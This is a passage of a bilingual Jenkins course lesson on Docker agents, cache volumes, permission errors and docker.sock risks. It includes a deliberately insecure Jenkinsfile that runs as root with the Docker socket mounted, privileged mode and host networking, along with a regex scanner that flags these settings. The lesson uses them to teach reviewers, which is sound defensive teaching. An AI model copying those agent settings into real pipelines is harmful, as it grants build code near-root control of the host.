export npm_config_audit=false npm_config_fund=false npm_config_update_notifier=false
export npm_config_registry=http://127.0.0.1:20421/ npm_config_fetch_retries=0

mkdir du-an goi cache
cd du-an
echo '{ "name": "thu", "version": "1.0.0" }' &gt; package.json
echo '{ "name": "lich-lab", "version": "1.0.0" }' &gt; ../goi/package.json
npm pack ../goi --cache "$tam/cache-tam" &gt; /dev/null 2&gt;&amp;1

chmod 500 "$tam/cache"   # r-x: readable, NOT writable
node -p '"quyền thư mục cache: " + (require("node:fs").statSync("../cache").mode &amp; 0o777).toString(8)'
npm install ./lich-lab-1.0.0.tgz --cache "$tam/cache" &gt; loi.log 2&gt;&amp;1 &amp;&amp; ma=0 || ma=$?
grep -E '^npm error (code|syscall) ' loi.log || true
echo "mã thoát: $ma"

echo "--- trả quyền ghi, chạy lại đúng lệnh đó"
chmod 700 "$tam/cache"
npm install ./lich-lab-1.0.0.tgz --cache "$tam/cache" &gt; /dev/null 2&gt;&amp;1 &amp;&amp; echo "mã thoát: 0"</code></pre>
<p>Run <code>chmod +x 03-cache-khong-ghi-duoc.sh &amp;&amp; ./03-cache-khong-ghi-duoc.sh</code>. "quyền thư mục cache" = cache folder mode, "mã thoát" = exit code, the separator line says "write permission restored, run the same command again":</p>
<div class="out">quyền thư mục cache: 500
npm error code EACCES
npm error syscall mkdir
mã thoát: 243
--- trả quyền ghi, chạy lại đúng lệnh đó
mã thoát: 0</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — meeting <code>EACCES</code> and adding <code>args '-u root'</code>.</strong> The red does go away, but files built into the workspace now belong to root. The next build running as a normal uid cannot delete them, and the code in the repo now runs with root rights inside the container. The right way: create the cache folder in the Dockerfile and <code>chown</code> it to the agent's uid. If a volume was already created with the wrong owner, remove it so it gets recreated: <code>docker compose exec --user jenkins agent docker volume rm labflow-npm</code>.</p></div>
<p>A relative of this error: the agent's uid does not exist in the image (say the agent is uid 1001 while the image only knows uid 1000). Then <code>HOME</code> is typically <code>/</code>, and any tool writing to <code>~</code> reports a permission error. The step <code>sh 'id; echo "HOME=$HOME"'</code> in <code>Jenkinsfile.node</code> exists to check exactly this.</p>

<h3>Maven, several images in one pipeline, and reuseNode</h3>
<p>For Spring Boot, the thing to keep is Maven's <strong>local repository</strong> (the on-machine library store), by default <code>&#36;{user.home}/.m2/repository</code>. The Jenkins documentation shows <code>args '-v $HOME/.m2:/root/.m2'</code>. Copy it with care: the plugin runs the container with the agent's uid, not root, so do not assume Maven will write into <code>/root</code>. Clearer is naming the repository explicitly with <code>-Dmaven.repo.local</code>. The file <code>ci-agent-maven/Dockerfile</code>:</p>
<pre><code class="language-text">FROM maven:3.9.9-eclipse-temurin-21
RUN mkdir -p /m2 &amp;&amp; chown 1000:1000 /m2</code></pre>
<p>One pipeline with both a Node API and a Java service, file <code>Jenkinsfile.hai-anh</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('API Node') {
      agent {
        docker {
          image 'node:22-bookworm-slim'
          reuseNode true
        }
      }
      steps {
        sh 'node --version &gt; phien-ban.txt'
      }
    }
    stage('Dich vu Spring') {
      agent {
        dockerfile {
          dir 'ci-agent-maven'
          args '-v labflow-m2:/m2'
          reuseNode true
        }
      }
      steps {
        sh 'mvn -B -Dmaven.repo.local=/m2/repository -version'
      }
    }
    stage('Doc lai') {
      steps {
        sh 'cat phien-ban.txt'
      }
    }
  }
}</code></pre>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">agent label linux</span><span class="lz-t">one node, one workspace</span><span class="lz-d">Allocated at the top of the pipeline and held throughout.</span></div>
<div class="lz-step"><span class="lz-k">API Node</span><span class="lz-t">node container + reuseNode</span><span class="lz-d">Writes <code>phien-ban.txt</code> into that workspace.</span></div>
<div class="lz-step"><span class="lz-k">Dich vu Spring</span><span class="lz-t">Maven container + reuseNode</span><span class="lz-d">Same workspace, plus the volume <code>labflow-m2</code>.</span></div>
<div class="lz-step"><span class="lz-k">Doc lai</span><span class="lz-t">runs directly on the agent</span><span class="lz-d">Can read the first stage's file.</span></div>
</div>
<p><em>What if</em> you drop <code>reuseNode true</code>? The stage then stops using the pipeline's spot and <strong>requests one more <code>node</code></strong>, which needs one more executor, while the pipeline still holds the executor it took at the top. The two Docker stages here have no label either, so the extra spot may be on another machine (if you filled in the "Docker label" setting, it follows that). There are two possibilities:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">a</span><div class="lz-nbody"><div class="lz-ntitle">No executor can take it</div><div class="lz-nsub">The lab only has <code>agent1</code> with 1 executor, and the pipeline holds it. With no other machine free, the build <strong>hangs in the queue</strong>, and no "No such file" error ever appears. This is the self-deadlock you met in lesson 1.2.</div></div></div>
<div class="lz-node"><span class="lz-badge">b</span><div class="lz-nbody"><div class="lz-ntitle">Another executor is free</div><div class="lz-nsub">The stage gets a different workspace: a folder with a suffix such as <code>…@2</code> on the same machine, or a workspace on another machine. Files written there do not come back to the pipeline's workspace by themselves. That other machine must also be able to use Docker, otherwise the stage fails earlier.</div></div></div>
</div>
<p>In case (b), what "Doc lai" does depends on <em>where</em> <code>phien-ban.txt</code> was written:</p>
<table>
<thead><tr><th><code>reuseNode</code> dropped on</th><th><code>phien-ban.txt</code> lives in</th><th>"Doc lai" (<code>cat phien-ban.txt</code>)</th></tr></thead>
<tbody>
<tr><td>stage "API Node"</td><td>the other workspace</td><td>Says "No such file", although the earlier stage was green.</td></tr>
<tr><td>stage "Dich vu Spring"</td><td>the pipeline's workspace (API Node still has <code>reuseNode</code>)</td><td>Still reads it: the Spring stage neither writes nor reads this file.</td></tr>
</tbody>
</table>
<p>One way the first row can fool you: workspaces are kept between builds. If an earlier run left <code>phien-ban.txt</code> in the pipeline's workspace, <code>cat</code> is still green but reads the <strong>old file</strong>. To see the real error, delete that file first, for example by running in a new job. And to move files between two genuinely different workspaces, use <code>stash</code>/<code>unstash</code> (put files aside and take them back within the same build).</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no Jenkins; this Jenkinsfile and the image were not run) — on your machine you should see:</strong> the Spring stage prints a Maven version and Java 21; the last stage prints the v22 Node version line. A real project replaces <code>-version</code> with <code>verify</code>. If the Maven image logs complaints about permissions on <code>/root</code>, read the section about running as a non-root user in the image's documentation. <strong>Done when:</strong> all three stages are green.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — three green stages, so the Maven cache works.</strong> Not yet. <code>mvn -version</code> only prints versions and downloads no library, so nothing is written to the <code>labflow-m2</code> volume. That step checks the <em>image</em> (Maven and Java are there), not the cache, and not write permission on <code>/m2</code>.</p></div>
<p>To really check the cache you need a project with a <code>pom.xml</code>, and you run <code>verify</code> twice. With no Java project yet, commit this minimal file as <code>thu-maven/pom.xml</code>:</p>
<pre><code class="language-text">&lt;project xmlns="http://maven.apache.org/POM/4.0.0"&gt;
  &lt;modelVersion&gt;4.0.0&lt;/modelVersion&gt;
  &lt;groupId&gt;lab&lt;/groupId&gt;
  &lt;artifactId&gt;thu-cache&lt;/artifactId&gt;
  &lt;version&gt;1.0&lt;/version&gt;
  &lt;properties&gt;
    &lt;maven.compiler.release&gt;21&lt;/maven.compiler.release&gt;
    &lt;project.build.sourceEncoding&gt;UTF-8&lt;/project.build.sourceEncoding&gt;
  &lt;/properties&gt;
&lt;/project&gt;</code></pre>
<p>I tried this file with <strong>real Maven on the authoring machine</strong> (macOS, Maven 3.9.11, Java 27; not inside a container), using the script <code>06-cache-maven.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# REAL Maven on the machine (not Docker): verify twice with one repository, count download lines.
set -euo pipefail
tam=$(mktemp -d)
cp thu-maven/pom.xml "$tam/"
for lan in 1 2; do
  mvn -B -f "$tam/pom.xml" -Dmaven.repo.local="$tam/repo" verify &gt; "$tam/$lan.log" 2&gt;&amp;1
  echo "lần $lan: $(grep -c 'Downloading from' "$tam/$lan.log" || true) dòng Downloading, $(grep -o 'BUILD [A-Z]*' "$tam/$lan.log")"
done
echo "trong kho có thư mục org: $(test -d "$tam/repo/org" &amp;&amp; echo có || echo không)"
rm -rf "$tam"</code></pre>
<div class="out">lần 1: 185 dòng Downloading, BUILD SUCCESS
lần 2: 0 dòng Downloading, BUILD SUCCESS
trong kho có thư mục org: có</div>
<p>The output reads: run 1 had many <code>Downloading</code> lines, run 2 had none, both succeeded, and the repository contains an <code>org</code> folder. With the same repository the second run downloads nothing. Your line count may differ with the Maven version. This measurement does not check the volume or the container uid's write permission; that part needs Jenkins.</p>
<p>Then run this <code>Jenkinsfile.thu-cache</code> (keep the <code>ci-agent-maven</code> folder in the repo):</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  stages {
    stage('Thu cache Maven') {
      agent {
        dockerfile {
          dir 'ci-agent-maven'
          args '-v labflow-m2:/m2'
          reuseNode true
        }
      }
      steps {
        sh 'mvn -B -f thu-maven/pom.xml -Dmaven.repo.local=/m2/repository verify'
        sh 'ls /m2/repository'
      }
    }
  }
}</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson — on your machine you should see:</strong> build twice. The first time (volume still empty) the log has many <code>Downloading from central</code> lines; the second time they are gone or far fewer. <code>ls /m2/repository</code> lists folders, for example <code>org</code>. <strong>Done when:</strong> both runs say <code>BUILD SUCCESS</code> and the second does not download again what the first one fetched. If the second run downloads exactly the same things, check the <code>args</code> line, the <code>-Dmaven.repo.local</code> path, and whether both builds ran on the same agent.</p></div>

<h3>docker.sock: the master key</h3>
<p><code>/var/run/docker.sock</code> is the socket (a local connection point) the client uses to give the daemon orders. The daemon runs as root by default. Docker's security documentation says only <em>trusted</em> users should control the daemon, because it can start a container that mounts the host's <code>/</code> folder and change it with no restriction. The Linux install page also warns that the <code>docker</code> group gives a user root-level privileges.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Someone edits the Jenkinsfile</span><span class="lz-d">A commit, a PR (pull request), or a leaked account.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">The build can call the daemon</span><span class="lz-d">Through a mounted socket, or by running commands on an agent that has Docker.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Start any container</span><span class="lz-d">Mount the host disk, privileged, host network.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Reach everything on that machine</span><span class="lz-d">Workspaces, caches, secret variables of other running jobs.</span></div>
</div>
<p>Three ways to give an agent Docker; none is "automatically safe":</p>
<table>
<thead><tr><th>Way</th><th>Which daemon</th><th>If the build is hostile code</th></tr></thead>
<tbody>
<tr><td>Mount the machine's <code>docker.sock</code></td><td>The host's main daemon</td><td>Holds nearly the whole machine and sees all other containers.</td></tr>
<tr><td>Separate dind (this lab)</td><td>A daemon inside a privileged container</td><td>Cannot see your machine's containers through the API, but this daemon is privileged, so it is <em>not</em> a solid wall.</td></tr>
<tr><td>Dedicated, throw-away build machines; or rootless Docker (daemon not running as root)</td><td>A less powerful daemon, or a machine holding nothing valuable</td><td>Damage is boxed in. More operational work.</td></tr>
</tbody>
</table>
<p>The lab's Jenkins agent uses dind because it is a one-person machine running your own code. The lab's GitLab <code>runner</code>, however, belongs to the first row of the table: it holds your real machine's socket (declared in lesson 0.1's <code>compose.yaml</code>), so a job it accepts may reach the main daemon depending on the runner configuration; only let it run your own code. Builds from forks (outsiders' copies of a repo) and single-use agents are in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">lesson 3.3</a>.</p>
<p>Something an intern can do in review right away: read the <code>args</code> line. The file <code>Jenkinsfile.xau</code> ("bad Jenkinsfile") collects the bad habits:</p>
<pre><code class="language-text">pipeline {
  agent {
    docker {
      image 'node'
      args '-u root -v /var/run/docker.sock:/var/run/docker.sock --privileged --network host'
    }
  }
  stages {
    stage('Test') {
      steps {
        sh 'npm ci &amp;&amp; npm test'
      }
    }
  }
}</code></pre>
<pre><code class="language-javascript">// Inspect a Jenkinsfile agent block: which flags grant too much? Text matching only, NOT a security scanner.
import fs from 'node:fs';

const luat = [
  [/docker&#92;.sock/, 'gắn docker.sock: build ra lệnh được cho daemon Docker'],
  [/--privileged/, '--privileged: container gần như không còn rào'],
  [/(-u|--user)[ =](root|0)&#92;b/, 'chạy bằng root trong container'],
  [/(-v|--volume) &#92;/:/, 'gắn cả ổ đĩa gốc của máy'],
  [/--(network|net)[ =]host/, 'dùng chung mạng của máy chủ'],
  [/--pid[ =]host/, 'thấy được tiến trình của máy chủ'],
  [/image '([^':@]+|[^']+:latest)'/, 'ảnh không ghim phiên bản'],
];

let tong = 0;
for (const tep of process.argv.slice(2)) {
  const dong = fs.readFileSync(new URL(tep, import.meta.url), 'utf8').split('&#92;n');
  console.log(&#96;== &#36;{tep}&#96;);
  let loi = 0;
  dong.forEach((d, i) =&gt; {
    for (const [mau, y] of luat) if (mau.test(d)) { loi++; console.log(&#96;  dòng &#36;{i + 1}: &#36;{y}&#96;); }
  });
  console.log(loi ? &#96;  &#36;{loi} chỗ cần hỏi lại&#96; : '  không thấy cờ nào trong danh sách');
  tong += loi;
}
process.exitCode = tong ? 1 : 0;</code></pre>
<p>Run <code>node 04-soi-quyen.mjs Jenkinsfile Jenkinsfile.hai-anh Jenkinsfile.xau</code>. The Vietnamese messages for line 4 and line 5: image not pinned; docker.sock mounted; privileged; runs as root; shares the host network. "không thấy cờ nào trong danh sách" = no flag from the list found:</p>
<div class="out">== Jenkinsfile
  không thấy cờ nào trong danh sách
== Jenkinsfile.hai-anh
  không thấy cờ nào trong danh sách
== Jenkinsfile.xau
  dòng 4: ảnh không ghim phiên bản
  dòng 5: gắn docker.sock: build ra lệnh được cho daemon Docker
  dòng 5: --privileged: container gần như không còn rào
  dòng 5: chạy bằng root trong container
  dòng 5: dùng chung mạng của máy chủ
  5 chỗ cần hỏi lại</div>
<p>The program only matches text. A flag written differently, hidden in a variable, or a <code>docker run</code> inside an <code>sh</code> script slips through. It is a reminder list for reviewers, not a shield.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "it runs in a container, so foreign code can do nothing".</strong> <code>agent { docker }</code> isolates the <em>toolbox</em>, not <em>whoever writes the Jenkinsfile</em>: they write <code>args</code> themselves. The container also receives the workspace and many of the build's environment variables. In 2021 Codecov's uploader script was altered to send CI environment variables elsewhere; such a script running in a container can still read that container's variables. Defence: keep secrets out of stages that do not need them, pin what you download, review every Jenkinsfile change.</p></div>

<h3>When it is red, where to look first</h3>
<table>
<thead><tr><th>Symptom</th><th>Usually because</th><th>Try</th></tr></thead>
<tbody>
<tr><td><code>docker compose exec</code> works but the pipeline cannot reach the daemon</td><td>The agent's SSH session lacks the three <code>DOCKER_…</code> variables</td><td>Set them on node <code>agent1</code>, under Environment variables</td></tr>
<tr><td><code>docker: not found</code> on the agent</td><td>The agent has no Docker client</td><td><code>docker version</code> as the agent's own user</td></tr>
<tr><td><code>permission denied</code> connecting to <code>docker.sock</code></td><td>The agent user has no rights on the socket</td><td>Understand the price before adding it to the <code>docker</code> group</td></tr>
<tr><td><code>cannot create …@tmp/durable-…/pid: Directory nonexistent</code></td><td>The daemon does not see the same file system as the agent (this message is in the plugin documentation)</td><td>Check the <code>agent_workspace</code> volume on both services</td></tr>
<tr><td><code>didn't run the expected command</code></td><td>The image's ENTRYPOINT</td><td><code>args "--entrypoint=''"</code> or change the image</td></tr>
<tr><td><code>curl</code>/<code>git</code> not found</td><td>A slim image does not ship it</td><td>A Dockerfile for CI</td></tr>
<tr><td><code>EACCES</code> on the cache</td><td>Volume owned by root, or <code>HOME=/</code></td><td><code>id</code>, <code>ls -ld</code> on the cache folder</td></tr>
</tbody>
</table>
<p>A side benefit: each build container has its own network, so two builds smoke-testing on the same port no longer collide as in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">lesson 1.2</a>, unless somebody adds <code>--network host</code>.</p>

<h3>cuongthai.com: is it needed</h3>
<div class="note-ct"><p>cuongthai.com currently builds its Docker images on a home machine, the VPS only pulls and swaps containers, and GitHub Actions only runs lint/typecheck. One project, one person, one set of versions: no need for Jenkins just to get <code>agent { docker }</code>. The reason for building at home also reminds CI of something: builds cost RAM and disk (on the VPS a build was once killed for running out of memory, exit 137, and the build cache once grew to 7.6 GB on the disk holding PostgreSQL). Docker agents are the same: images and cache volumes pile up and need a clean-up schedule (commands in the next section). The mechanism pays off when <em>many projects with many tool versions</em> share a few build machines.</p></div>

<h3>How companies do it</h3>
<ul>
<li>Build images are pinned by version or digest, often from an internal registry; a platform team maintains a few standard ones.</li>
<li>The CI Dockerfile lives in the repo and is reviewed like code.</li>
<li>Docker-capable agents carry their own label; Jenkins also has a "Docker label" setting (system or folder level) to say which agents take Docker pipelines.</li>
<li><code>docker.sock</code> or <code>--privileged</code> are not added at each team's whim; they need a reason and an approver.</li>
<li>A scheduled job cleans old images, containers and volumes on agents.</li>
<li>Typical intern tasks: "the pipeline went red after an image change", "add a cache to a slow build", "move a hand-installed job to a Docker agent".</li>
</ul>

<h4>Inspect and clean the disk of the lab's dind daemon</h4>
<p>Pipeline images and volumes live on the <em>dind</em> daemon, so typing <code>docker system df</code> directly on your machine will not show them. Go through the agent:</p>
<pre><code class="language-bash"># Run inside jgc-lab/lab, when NO build is running. Type line by line, do not run the whole file.
docker compose exec --user jenkins agent docker system df -v
docker compose exec --user jenkins agent docker image prune
docker compose exec --user jenkins agent docker builder prune
docker compose exec --user jenkins agent docker volume ls
docker compose exec --user jenkins agent docker volume rm labflow-m2</code></pre>
<table>
<thead><tr><th>Command</th><th>What it does</th></tr></thead>
<tbody>
<tr><td><code>docker system df -v</code></td><td>Read only: how much images, containers, volumes and build cache take. Run it before and after cleaning.</td></tr>
<tr><td><code>docker image prune</code></td><td>Removes "dangling" images (no tag left). With <code>-a</code> it removes every image no container uses, so later builds must pull or rebuild.</td></tr>
<tr><td><code>docker builder prune</code></td><td>Removes unused <code>docker build</code> cache; the next image build may be slow.</td></tr>
<tr><td><code>docker volume rm &lt;name&gt;</code></td><td>Removes exactly one volume, for example <code>labflow-m2</code>. The data is gone for good and the next build downloads again.</td></tr>
</tbody>
</table>
<div class="callout danger"><p><strong>Do not delete a volume while a build is using it.</strong> Check that Jenkins has no running build before cleaning. Docker refuses to remove a volume still attached to a container; do not force it by removing that container. Read the confirmation question of <code>prune</code> before typing <code>y</code>. These commands were not run in this lesson.</p></div>

<h3>What interviewers ask</h3>
<p><strong>1. (Intern/Fresher) How does <code>agent { label 'linux' }</code> differ from <code>agent { docker }</code>?</strong><br>Model answer: a label picks a <em>machine</em>, and the tools are whatever is installed on it; docker still needs a machine, but the steps run in a container from the chosen image. Follow-up: "why does that reduce 'works on my machine' failures?" Common mistake: saying a Docker agent needs no machine at all.</p>
<p><strong>2. (Intern/Fresher) <code>agent { docker }</code> or <code>agent { dockerfile }</code>?</strong><br>Model answer: if a ready image is enough, <code>docker</code>; if a tool is missing or permissions must be prepared, <code>dockerfile</code>, with that Dockerfile versioned in Git. Follow-up: "why not install with <code>sh</code> in the pipeline?" Common mistake: reusing the production app Dockerfile for tests without checking what is in it.</p>
<p><strong>3. (1–2 years) Builds became slower in containers. What do you check?</strong><br>Model answer: does the download cache survive between builds, is the cache path right for the user in the container, is the image pulled/built every time, does the build move between agents. Follow-up: "why not cache <code>node_modules</code> with <code>npm ci</code>?" Common mistake: guessing without opening the log to find the slow step.</p>
<p><strong>4. (3+ years) A team wants to mount <code>docker.sock</code> to build images. Your answer?</strong><br>Model answer: it grants near-root on the daemon's machine to everyone who can edit the pipeline; split agents by trust level, prefer single-use machines, or an image builder that needs no daemon (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">lesson 8.1</a>), or agents on a cluster (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">lesson 3.2</a>). Follow-up: "does dind solve it?" Common mistake: saying "dind is safe" although it needs privileged mode.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b31</code>, save <code>02-cache-npm.mjs</code> and run it. Predict the six numbers first, then change the array <code>[1, 2, 3]</code> in the "with a volume" loop to <code>[1, 2, 3, 4, 5]</code> and run again.</li>
<li>Save <code>Jenkinsfile.xau</code> and <code>04-soi-quyen.mjs</code>. Run <code>node 04-soi-quyen.mjs Jenkinsfile.xau</code>, then fix the file until no warning is left.</li>
<li>Save <code>01-lenh-docker-run.mjs</code> and <code>Jenkinsfile.node</code>. Add the line <code>args '-v labflow-npm:/npm-cache'</code> to the <code>docker</code> block, predict where it appears in the command, then run to check.</li>
<li>If the lab is up: run <code>Jenkinsfile.node</code>, read the Smoke error, then switch to the <code>Jenkinsfile</code> with <code>ci-agent</code>.</li>
</ol><p><strong>Done when:</strong> in step 1 builds 4 and 5 print <code>tải 0 gói</code> and the total is still 4; step 2 prints <code>không thấy cờ nào trong danh sách</code>; in step 3 the line <code>-v labflow-npm:/npm-cache</code> sits right after <code>-u 1000:1000</code>; step 4 (if done) Smoke is green after the switch.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Docker daemon</span><span class="v">The process that actually creates and runs containers.</span></div>
<div class="kv"><span class="k">docker.sock</span><span class="v">The path by which a client sends orders to the daemon on the same machine.</span></div>
<div class="kv"><span class="k">dind (Docker in Docker)</span><span class="v">A daemon running inside a container, usually needing privileged mode.</span></div>
<div class="kv"><span class="k">named volume</span><span class="v">Data kept by Docker that outlives containers.</span></div>
<div class="kv"><span class="k">uid / gid</span><span class="v">User and group numbers; Linux file permissions follow the number, not the name.</span></div>
<div class="kv"><span class="k">reuseNode</span><span class="v">Makes a Docker stage run on the same node and workspace as the pipeline.</span></div>
<div class="kv"><span class="k">ENTRYPOINT</span><span class="v">The image's entry command; it must go on to run the <code>cat</code> it is given.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li><code>agent { docker }</code> still needs an agent that can use Docker; the image only swaps the toolbox for the steps.</li>
<li>The plugin runs <code>docker run</code> with the agent's uid, mounts the workspace at the same path, then <code>docker exec</code>s each step.</li>
<li>If a tool is missing or permissions need preparing, write a CI Dockerfile and pin image versions.</li>
<li>The npm/Maven cache must live on a volume the build's uid can write to, and it is only an accelerator.</li>
<li>Whoever controls the Docker daemon has near-administrator power over that machine; privileged dind is not a wall.</li>
</ul>

<h3>Sources</h3>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using Docker with Pipeline</span><span class="lc-sub">Docker agents, caching, multiple containers.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/syntax/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">Every option of docker and dockerfile agents.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/installing/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Installing with Docker</span><span class="lc-sub">The dind setup and why it needs privileged mode.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/docker-workflow/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Docker Pipeline plugin</span><span class="lc-sub">The plugin behind this syntax.</span></span>
</a>
<a class="link-card" href="https://github.com/jenkinsci/docker-workflow-plugin/blob/master/src/main/java/org/jenkinsci/plugins/docker/workflow/WithContainerStep.java" target="_blank" rel="noopener">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">WithContainerStep (source)</span><span class="lc-sub">How the container is started and the workspace mounted.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Docker — Engine security</span><span class="lc-sub">Why only trusted users may control the daemon.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/install/linux-postinstall/" target="_blank" rel="noopener">
  <span class="lc-ico">👥</span>
  <span class="lc-body"><span class="lc-title">Docker — Linux post-install</span><span class="lc-sub">The warning about the docker group.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/storage/volumes/" target="_blank" rel="noopener">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Docker — Volumes</span><span class="lc-sub">What happens when a volume is first mounted.</span></span>
</a>
<a class="link-card" href="https://docs.npmjs.com/cli/v10/commands/npm-ci" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">npm ci</span><span class="lc-sub">Lockfile install and node_modules removal.</span></span>
</a>
<a class="link-card" href="https://maven.apache.org/settings.html" target="_blank" rel="noopener">
  <span class="lc-ico">☕</span>
  <span class="lc-body"><span class="lc-title">Maven — Settings</span><span class="lc-sub">The local repository and its default location.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update</span><span class="lc-sub">The official account of the 2021 uploader compromise.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.1 · Agent Docker</span>
<h2>agent { docker } cho mỗi build một bộ công cụ sạch, nhưng cache phải tự giữ và quyền Docker phải tự canh</h2>
<p class="lead">Bài này trả lời: làm sao build LabFlow trong đúng Node 22 (hoặc Maven) mà không cài gì lên agent; khi nào dùng ảnh có sẵn, khi nào tự viết Dockerfile; giữ cache npm/Maven bằng cách nào; và vì sao ai ra lệnh được cho Docker thì gần như cầm cả máy. Học xong, bạn viết được <code>agent { docker }</code>, <code>agent { dockerfile }</code> và đọc được lỗi quyền hay gặp.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): dự án A cần Node 22, dự án B còn ở Node 18, dịch vụ C viết bằng Java cần Maven. Cả ba dùng chung vài máy build. Nếu cài thẳng lên máy, mỗi lần nâng phiên bản là một lần cả ba có thể đỏ. Mentor bảo: "cho mỗi pipeline chạy trong container đi em". Đó là bài này.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — container job</a> và <a href="/courses/docker/learn?lessonSlug=dk-7-1-ba-cach-gan">Docker 7.1 — Vì sao container quên</a>: các bước có thể chạy <em>bên trong</em> một ảnh, và thứ ghi trong container sẽ mất khi container bị xoá, trừ khi nằm trên volume (ổ chứa do Docker quản) hay bind mount (gắn thư mục máy chủ). Bài này không giảng lại. Nó đi vào chỗ Jenkins khác: plugin tự dựng lệnh <code>docker run</code> trên agent của <em>bạn</em>, bằng quyền Docker mà <em>bạn</em> phải cấp.</p></div>

<p>Cần có: lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>, khái niệm agent và label ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>, bộ khung Jenkinsfile ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-1-cau-truc">bài 2.1</a> (đã commit <code>package-lock.json</code>).</p>

<h3>Liên tưởng: bếp thuê theo từng bữa</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Agent (máy làm việc) = toà nhà có điện nước</span><span class="v">Máy thật hoặc container lâu dài, nơi Jenkins gửi việc tới.</span></div>
<div class="kv"><span class="k">Image (ảnh) = bản thiết kế một gian bếp</span><span class="v">Ghi rõ có bếp gì, dao gì. Node 22 hay Maven là hai bản thiết kế.</span></div>
<div class="kv"><span class="k">Container build = gian bếp dựng cho một bữa</span><span class="v">Nấu xong thì dỡ. Bữa sau không ăn phải đồ thừa của bữa trước.</span></div>
<div class="kv"><span class="k">Workspace (thư mục làm việc) = bàn để nguyên liệu</span><span class="v">Nằm ở toà nhà, được kê vào gian bếp. Dỡ bếp, bàn vẫn còn.</span></div>
<div class="kv"><span class="k">Cache volume (ổ cache) = tủ đồ khô dùng chung</span><span class="v">Gạo, gia vị đã mua thì cất lại, bữa sau khỏi đi chợ.</span></div>
<div class="kv"><span class="k">docker.sock (cửa ra lệnh cho Docker) = chìa khoá tổng</span><span class="v">Ai cầm nó dựng được gian bếp nào cũng được, kể cả gian đục thẳng vào két của toà nhà.</span></div>
</div>

<h3>Bức tranh: bốn tầng từ Jenkins tới lệnh của bạn</h3>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Controller</span><span class="lz-v">Đọc Jenkinsfile, xếp hàng, chọn agent theo label. Không build ở đây.</span></div>
<div class="lz-layer"><span class="lz-k">Agent (label linux)</span><span class="lz-v">Giữ workspace. Có lệnh <code>docker</code> (client, phần gửi lệnh).</span></div>
<div class="lz-layer"><span class="lz-k">Docker daemon (dịch vụ chạy nền của Docker)</span><span class="lz-v">Phần thật sự tạo container. Client nói chuyện với nó qua <code>docker.sock</code> hoặc qua mạng.</span></div>
<div class="lz-layer"><span class="lz-k">Container build</span><span class="lz-v">Ảnh bạn chọn. Mỗi bước <code>sh</code> chạy trong này, trên workspace được gắn vào.</span></div>
</div>
<p>Chỗ người mới hay nhầm: <code>agent { docker }</code> <em>không</em> sinh ra agent mới từ hư không. Bạn vẫn cần một agent đã nối với Jenkins và dùng được Docker. Ảnh chỉ thay <em>bộ công cụ</em> cho các bước.</p>

<h3>Plugin làm gì sau lưng bạn</h3>
